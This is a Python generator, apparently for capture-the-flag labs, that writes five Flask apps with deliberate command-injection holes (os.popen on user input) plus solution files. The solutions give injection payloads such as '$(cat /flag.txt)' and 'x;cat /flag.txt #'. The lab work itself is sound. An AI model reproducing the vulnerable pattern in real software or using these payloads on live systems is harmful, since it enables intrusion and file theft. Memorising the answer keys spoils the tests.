"""Command injection emitters (069-073; 068 hand-crafted)."""

def register(D, wf, we, wp, sol, RF, RFR, RFL, RFJ, PE, PEJ, df, de, dp,
             BOT, mainb, slug, write):

    def _flask_cmdi(s, route, app_extra="", apt="iputils-ping curl"):
        from build_scenarios import dock_flask
        return None  # not used

    # 069 — filename in conversion
    def emit_069(s):
        app = '''import os, tempfile
from flask import Flask, request
app=Flask(__name__)

@app.route("/convert", methods=["POST"])
def cv():
    f = request.files.get("file")
    if not f: return "no file", 400
    p = os.path.join(tempfile.gettempdir(), f.filename); f.save(p)
    # VULN: shell concat with filename
    out = os.popen(f"file {p} 2>&1").read()
    return f"<pre>{out}</pre>"

@app.route("/")
def home(): return "POST file= multipart"
@app.route("/healthz")
def hz(): return "ok"
if __name__=="__main__":
    app.run(host="0.0.0.0", port=80)
'''
        d = wf(s, app)
        body = "Upload with filename `x;cat /flag.txt #` — output contains the flag."
        write(d / "solution.md", sol(s, body))
    D["069"] = emit_069

    # 070 — Blind cmd injection via DNS lookup (uses sleep)
    def emit_070(s):
        app = '''import os, time
from flask import Flask, request
app=Flask(__name__)
LAST = {"out": ""}

@app.route("/dns")
def dns():
    h = request.args.get("host","example.com")
    # VULN: shell concat; output is NOT returned (truly blind)
    LAST["out"] = os.popen(f"getent hosts {h} 2>/dev/null > /tmp/r; cat /tmp/r").read()
    return "queued"

@app.route("/peek")
def peek():
    return LAST["out"] or "(empty)"

@app.route("/")
def home(): return "/dns?host=... — blind. Inject ;cat /flag.txt > /tmp/r;# then GET /peek"
@app.route("/healthz")
def hz(): return "ok"
if __name__=="__main__":
    app.run(host="0.0.0.0", port=80)
'''
        d = wf(s, app)
        body = "`/dns?host=x;cat /flag.txt > /tmp/r;#` then `/peek`."
        write(d / "solution.md", sol(s, body))
    D["070"] = emit_070

    # 071 — Curl webhook fetch
    def emit_071(s):
        app = '''import os
from flask import Flask, request
app=Flask(__name__)

@app.route("/fetch")
def fetch():
    u = request.args.get("url","http://example.com")
    out = os.popen(f"curl -s {u} 2>&1").read()
    return f"<pre>{out[:2000]}</pre>"

@app.route("/")
def home(): return "/fetch?url=..."
@app.route("/healthz")
def hz(): return "ok"
if __name__=="__main__":
    app.run(host="0.0.0.0", port=80)
'''
        d = wf(s, app, apt="curl")
        body = "`/fetch?url=$(cat /flag.txt)` or backtick injection."
        write(d / "solution.md", sol(s, body))
    D["071"] = emit_071

    # 072 — EXIF cmd injection (white-box) — emulated by reading "comment" field directly
    def emit_072(s):
        app = '''import os
from flask import Flask, request
app=Flask(__name__)

@app.route("/upload", methods=["POST"])
def up():
    f = request.files.get("file")
    if not f: return "no", 400
    p = "/tmp/img"; f.save(p)
    # Pretend exiftool extraction; we read 'comment' field from form
    comment = request.form.get("comment", "")
    out = os.popen(f"echo Processing comment={comment}").read()
    return f"<pre>{out}</pre>"

@app.route("/")
def home(): return "POST file=... comment=..."
@app.route("/healthz")
def hz(): return "ok"
if __name__=="__main__":
    app.run(host="0.0.0.0", port=80)
'''
        d = wf(s, app)
        body = "Upload with `comment=$(cat /flag.txt)`."
        write(d / "solution.md", sol(s, body))
    D["072"] = emit_072

    # 073 — SMTP server name in mail config
    def emit_073(s):
        app = '''import os
from flask import Flask, request
app=Flask(__name__)

@app.route("/mail/test", methods=["POST"])
def t():
    server = request.form.get("smtp","localhost")
    out = os.popen(f"timeout 1 nc -zv {server} 25 2>&1; echo done").read()
    return f"<pre>{out}</pre>"

@app.route("/")
def home(): return "POST /mail/test smtp=..."
@app.route("/healthz")
def hz(): return "ok"
if __name__=="__main__":
    app.run(host="0.0.0.0", port=80)
'''
        d = wf(s, app, apt="netcat-openbsd")
        body = "`curl -d 'smtp=x;cat /flag.txt' http://localhost:8073/mail/test`."
        write(d / "solution.md", sol(s, body))
    D["073"] = emit_073
